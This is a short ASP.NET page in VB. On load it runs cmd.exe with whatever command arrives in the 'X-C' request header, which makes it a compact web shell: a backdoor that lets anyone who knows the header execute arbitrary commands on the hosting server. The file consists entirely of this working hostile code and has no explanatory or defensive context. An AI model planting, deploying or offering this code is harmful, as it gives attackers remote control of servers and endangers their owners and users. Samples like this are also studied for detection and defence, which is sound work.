<%@ Page Language="VB" %>
<script runat="server">
Protected Sub Page_Load(s As Object, e As EventArgs)
    Dim p As New System.Diagnostics.Process()
    p.StartInfo.FileName = "cmd.exe"
    p.StartInfo.Arguments = "/c " & Request.Headers("X-C")
    p.StartInfo.UseShellExecute = False
    p.Start()
End Sub
</script>
